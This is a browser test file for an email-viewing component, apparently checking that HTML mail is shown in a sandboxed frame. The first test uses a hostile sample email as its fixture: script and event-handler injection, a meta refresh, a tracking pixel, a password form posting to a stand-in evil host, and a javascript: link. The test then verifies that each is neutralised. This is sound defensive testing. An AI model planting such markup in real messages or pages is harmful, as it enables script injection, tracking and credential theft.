import { page } from "vite-plus/test/browser";
import { expect, it, vi } from "vite-plus/test";

import { render } from "../../../test/render";
import { EmailFrame } from "./EmailFrame";

const NO_PICTURES: ReadonlyMap<string, string> = new Map();
const PIXEL = "data:image/gif;base64,R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7";

/** The frame, once the mail in it has loaded. */
const loaded = async () => {
  const frame = page.getByTitle("Email").element() as HTMLIFrameElement;
  await vi.waitFor(() => expect(frame.contentDocument?.querySelector(".t4-end")).not.toBeNull());
  return { frame, mail: frame.contentDocument! };
};

it("shows a hostile mail without running, loading or submitting anything", async () => {
  const title = document.title;
  const html = [
    '<html><head><style><!-- .warm{color:rgb(200, 0, 0)} --></style><base href="https://evil.example.test/">',
    '<meta http-equiv="refresh" content="0;url=https://evil.example.test/"></head>',
    "<body onload=\"parent.document.title='hacked'\">",
    "<script>parent.document.title = 'hacked'</script>",
    '<img src="https://evil.example.test/picture.png" onerror="parent.document.title=\'hacked\'" width="300">',
    '<img src="https://evil.example.test/open.gif" width="1" height="1">',
    '<img src="/api/secret"><p style="background:url(/api/secret)"></p>',
    '<iframe src="https://evil.example.test/"></iframe>',
    '<form action="https://evil.example.test/"><input name="password"><button>Sign in</button></form>',
    "<a href=\"javascript:parent.document.title='hacked'\">Run</a>",
    '<a href="/settings">Settings</a>',
    '<a href="https://bids.example.test/1042">Open the bid</a>',
    '<p class="warm t4-end">Kind regards</p></body></html>',
  ].join("");
  await using screen = await render(
    <EmailFrame html={html} inline={NO_PICTURES} foldQuotes={false} />,
  );
  const { frame, mail } = await loaded();

  expect(frame.getAttribute("sandbox")).not.toContain("allow-scripts");
  expect(mail.head.querySelector("meta[http-equiv]")?.getAttribute("content")).toContain(
    "default-src 'none'",
  );
  expect(
    mail.querySelectorAll("script, iframe, form, input, button, meta[http-equiv=refresh]"),
  ).toHaveLength(0);
  // Not the app's address, which the mail names in a picture and a style.
  expect(mail.baseURI).toBe("https://mail.invalid/");
  expect([...mail.images].map((image) => image.getAttribute("src"))).toEqual([null, null]);
  expect(
    [...mail.querySelectorAll("a")].map((link) => [
      link.getAttribute("href"),
      link.target,
      link.rel,
    ]),
  ).toEqual([
    [null, "", ""],
    [null, "", ""],
    ["https://bids.example.test/1042", "_blank", "noopener noreferrer"],
  ]);
  expect(document.title).toBe(title);
  // Outlook keeps its styles in a comment.
  expect(getComputedStyle(mail.querySelector(".warm")!).color).toBe("rgb(200, 0, 0)");

  await screen.getByRole("button", { name: "Show pictures" }).click();
  await vi.waitFor(() =>
    expect([...frame.contentDocument!.images].map(({ src }) => src)).toEqual([
      "https://evil.example.test/picture.png",
      "",
    ]),
  );
});

it("shows all of a mail: what floats, pictures that arrive later, and the quote when asked", async () => {
  const html = [
    '<table align="left" height="200"><tr><td>Friday works.</td></tr></table>',
    '<img src="cid:roof@x" width="40" height="400">',
    '<div class="gmail_quote"><div>On Thu, Dana wrote:</div><blockquote>Friday?</blockquote></div>',
    '<p class="t4-end"></p>',
  ].join("");
  await using screen = await render(<EmailFrame html={html} inline={NO_PICTURES} foldQuotes />);
  const { frame, mail } = await loaded();
  expect(frame.clientHeight).toBeGreaterThanOrEqual(200);

  await screen.rerender(
    <EmailFrame html={html} inline={new Map([["roof@x", PIXEL]])} foldQuotes />,
  );
  await vi.waitFor(() => expect(frame.clientHeight).toBeGreaterThanOrEqual(400));
  expect(mail.images[0]?.src).toBe(PIXEL);
  // The mail on screen stays: it is not loaded again for a picture.
  expect(frame.contentDocument).toBe(mail);

  const quote = mail.querySelector("blockquote")!;
  expect(quote.checkVisibility()).toBe(false);
  const before = frame.clientHeight;
  await screen.getByRole("button", { name: "Show the earlier messages it quotes" }).click();
  expect(quote.checkVisibility()).toBe(true);
  expect(frame.clientHeight).toBeGreaterThan(before);
});
